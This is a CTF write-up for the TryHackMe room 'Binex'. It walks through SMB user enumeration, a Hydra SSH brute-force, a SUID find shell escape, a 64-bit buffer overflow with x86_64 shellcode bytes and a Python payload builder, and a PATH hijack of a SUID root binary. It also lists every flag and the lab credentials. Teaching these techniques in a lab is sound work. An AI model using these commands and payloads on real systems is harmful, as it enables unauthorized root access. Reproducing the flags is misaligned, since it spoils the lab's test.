---
tags:
  - CTF
  - TryHackMe
  - writeup
  - 64-bit
  - binary-exploitation
  - bof
  - buffer-overflow
  - enum4linux
  - gtfobins
  - hydra
  - include
  - linux
  - path-manipulation
  - privesc
  - suid
  - smb-enumeration
  - ssh-brute-force
  - suid-find
  - 64-bit-buffer-overflow
difficulty: Medium
platform: TryHackMe
date: 2026-03-25
status: Pwned ✅
flags:
  flag: THM{exploit_the_SUID}
---

# Binex — TryHackMe

## Room Info
- **Platform:** TryHackMe
- **Difficulty:** Medium
- **Category:** SMB Enumeration / SSH Brute-Force / SUID find / 64-bit Buffer Overflow / PATH Manipulation
- **Link:** https://tryhackme.com/r/room/binex
- **Creator:** DesKel

---

## Summary

A three-stage Linux privilege escalation lab focused on binary exploitation techniques. Initial access is via enum4linux user enumeration + Hydra SSH brute-force on user `tryhackme`. Three distinct privesc techniques chain through three users: tryhackme → des (SUID `find` via GTFOBins), des → kel (64-bit buffer overflow on a custom SUID binary with a 600-byte buffer accepting 1000 bytes of input), kel → root (PATH variable manipulation on a SUID root binary that calls `ps` via `system()`). Each flag is in a different user's home directory, and each flag file helpfully provides credentials for that user if you need to SSH in directly.

---

## Flags

| Task | Answer |
|------|--------|
| Initial access credentials | `tryhackme:thebest` |
| SUID Binary 1 (des flag) | `THM{exploit_the_SUID}` |
| Buffer Overflow Binary 2 (kel flag) | `THM{buffer_overflow_in_64_bit}` |
| PATH Manipulation Binary 3 (root flag) | `THM{SUID_binary_and_PATH_exploit}` |

---

## Enumeration

### Port Scan

```bash
nmap -sC -sV -p- <TARGET_IP>
```

```
22/tcp  open  ssh         OpenSSH 7.6p1 Ubuntu
139/tcp open  netbios-ssn Samba smbd 3.X-4.X
445/tcp open  netbios-ssn Samba smbd 4.3.11-Ubuntu
```

### SMB User Enumeration

```bash
enum4linux -a <TARGET_IP>
```

Discovered users in RID range 1000-1003:
- `tryhackme` (longest username, hint says insecure password)
- `des`
- `kel`
- `noentry`

SMB shares (`print$`, `IPC$`) contain nothing useful. The value here is the username enumeration.

### SSH Brute-Force

Room hint: "the longest username in RID range 1000-1003 has an insecure password."

```bash
hydra -l tryhackme -P /usr/share/wordlists/rockyou.txt ssh://<TARGET_IP>
# [22][ssh] login: tryhackme   password: thebest
```

```bash
ssh tryhackme@<TARGET_IP>
```

---

## Binary 1 -- SUID find (tryhackme → des)

### Discovery

```bash
find / -type f -perm -u=s -user des -ls 2>/dev/null
# 262721 236 -rwsr-sr-x 1 des des 238080 Nov 5 2017 /usr/bin/find
```

`/usr/bin/find` has the SUID bit set and is owned by `des`.

### GTFOBins Exploitation

```bash
/usr/bin/find . -exec /bin/bash -p \; -quit
```

```
bash-4.4$ whoami
des
```

### Flag 1

```bash
cat /home/des/flag.txt
```

```
Good job on exploiting the SUID file. Never assign +s to any system executable files.
Remember, Check gtfobins.

You flag is THM{exploit_the_SUID}

login credential (In case you need it)
username: des
password: destructive_72656275696c64
```

---

## Binary 2 -- 64-bit Buffer Overflow (des → kel)

### Discovery

In `/home/des/`:

```
-rwsr-xr-x 1 kel kel 8600 bof       (SUID, owned by kel)
-rw-r--r-- 1 root root 335 bof64.c   (source code)
```

### Source Code Analysis (bof64.c)

```c
int foo(){
    char buffer[600];
    int characters_read;
    printf("Enter some string:\n");
    characters_read = read(0, buffer, 1000);
    printf("You entered: %s", buffer);
    return 0;
}

void main(){
    setresuid(geteuid(), geteuid(), geteuid());
    setresgid(getegid(), getegid(), getegid());
    foo();
}
```

The buffer is 600 bytes but `read()` accepts 1000 bytes. Classic stack buffer overflow. The `setresuid`/`setresgid` calls ensure the SUID privileges are maintained in the spawned process.

### Exploitation

**Architecture:** 64-bit (x86_64)

**Offset calculation:**
- Buffer: 600 bytes
- RBP overwrite: 600 + 8 = 608 bytes
- RIP overwrite: 608 + 8 = 616 bytes

**Strategy:** NOP sled + shellcode, with return address pointing into the NOP sled on the stack.

**Step 1: Find the offset and stack address using GDB**

```bash
gdb ./bof
run < <(python3 -c 'print("A" * 700)')
# Examine RSP to find buffer location on stack
```

**Step 2: Generate 64-bit shellcode**

Using a 27-byte x86_64 `/bin/sh` shellcode from shell-storm:

```
\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05
```

**Step 3: Build the payload**

```bash
python3 -c '
import sys
nop_sled = b"\x90" * (616 - 27)
shellcode = b"\x31\xc0\x48\xbb\xd1\x9d\x96\x91\xd0\x8c\x97\xff\x48\xf7\xdb\x53\x54\x5f\x99\x52\x57\x54\x5e\xb0\x3b\x0f\x05"
ret_addr = b"\xPP\xPP\xPP\xPP\xPP\xPP\x00\x00"  # Address in NOP sled (little-endian)
sys.stdout.buffer.write(nop_sled + shellcode + ret_addr)
' | ./bof
```

> [!note] Finding the Return Address
> Use GDB to examine the stack after sending the NOP sled. Pick an address near the middle of the NOP sled for reliability. The address must be in little-endian format for x86_64.

```
$ whoami
kel
```

### Flag 2

```bash
cat /home/kel/flag.txt
```

```
You flag is THM{buffer_overflow_in_64_bit}

The user credential
username: kel
password: kelvin_74656d7065726174757265
```

> [!tip] 64-bit BOF Key Differences from 32-bit
> In 64-bit, addresses are 8 bytes (not 4), registers are named RAX/RBP/RSP/RIP (not EAX/EBP/ESP/EIP), and the NOP sled + shellcode must account for 64-bit address space. The offset to RIP is buffer_size + 8 (RBP) + 8 (RIP).

---

## Binary 3 -- PATH Manipulation (kel → root)

### Discovery

In `/home/kel/`:

```
-rwsr-xr-x 1 root root 8392 exe      (SUID root)
-rw-r--r-- 1 root root   76 exe.c    (source code)
```

### Source Code (exe.c)

```c
#include <unistd.h>

void main(){
    setuid(0);
    setgid(0);
    system("ps");
}
```

The binary sets UID/GID to root and calls `ps` via `system()` **without a full path**. The `system()` function uses the `PATH` environment variable to resolve the `ps` command.

### PATH Variable Exploitation

Create a malicious `ps` in `/tmp` that spawns a shell, then prepend `/tmp` to `PATH`:

```bash
cd /tmp
echo '/bin/bash' > ps
chmod +x ps
export PATH=/tmp:$PATH
cd /home/kel
./exe
```

```
root@THM_exploit:~# id
uid=0(root) gid=0(root) groups=0(root),1001(des)
```

When `exe` calls `system("ps")`, it searches `PATH` from left to right. Since `/tmp` is first, it finds and executes `/tmp/ps` (our bash shell) instead of `/usr/bin/ps`. Because the binary is SUID root with `setuid(0)`, the shell runs as root.

### Root Flag

```bash
cat /root/root.txt
# THM{SUID_binary_and_PATH_exploit}
```

---

## User Credential Summary

Each flag file provides credentials for that user (useful if you need to SSH in directly for debugging):

| User | Password | How Obtained |
|------|----------|-------------|
| tryhackme | `thebest` | Hydra SSH brute-force |
| des | `destructive_72656275696c64` | Provided in flag1.txt |
| kel | `kelvin_74656d7065726174757265` | Provided in flag2.txt |

---

## Key Lessons

> [!tip] SUID find → Instant Shell
> `find` with SUID is one of the most reliable GTFOBins privesc vectors: `find . -exec /bin/bash -p \; -quit`. The `-p` flag preserves the effective UID from the SUID binary. Always check `find / -perm -u=s` early in enumeration.

> [!tip] 64-bit Buffer Overflow Fundamentals
> When `read()` accepts more bytes than the buffer can hold, the return address on the stack can be overwritten. In 64-bit: offset = buffer_size + 8 (saved RBP) + 8 (saved RIP). Place a NOP sled before the shellcode and point the return address into the sled for reliability.

> [!tip] PATH Manipulation with system()
> When a SUID binary calls a command via `system()` without a full path (e.g., `system("ps")` instead of `system("/usr/bin/ps")`), the attacker can create a malicious version of that command in a writable directory and prepend it to `PATH`. This is why SUID programs should always use absolute paths for command execution.

> [!tip] enum4linux for Username Discovery
> SMB enumeration with enum4linux can reveal local usernames even when shares are inaccessible. The RID cycling technique (`-r` flag or default with `-a`) extracts usernames from the SAM database, which are then usable for SSH brute-forcing or other authentication attacks.

> [!tip] Three Escalation Patterns in One Box
> This room covers the three most common Linux privesc categories: SUID binary abuse (GTFOBins), binary exploitation (buffer overflow), and environment manipulation (PATH hijacking). Knowing all three and when to apply each one is essential for cert exams and real engagements.

---


---

## Lessons Learned

**Privilege escalation** — always enumerate SUID binaries, sudo permissions, and cron jobs systematically.

## Tools Used

- `nmap`, `enum4linux` (SMB enumeration)
- `hydra` (SSH brute-force)
- GTFOBins (`find` SUID exploitation)
- `gdb` / `gdb-peda` (buffer overflow debugging)
- `msfvenom` or shell-storm (shellcode generation)
- Python3 (exploit payload construction)
- `ssh`

---

## Tags

#ctf #thm #tryhackme #suid #buffer-overflow #bof #64-bit #path-manipulation #gtfobins #enum4linux #hydra #privesc #binary-exploitation #linux

---

*TryHackMe — Binex | Pwned*
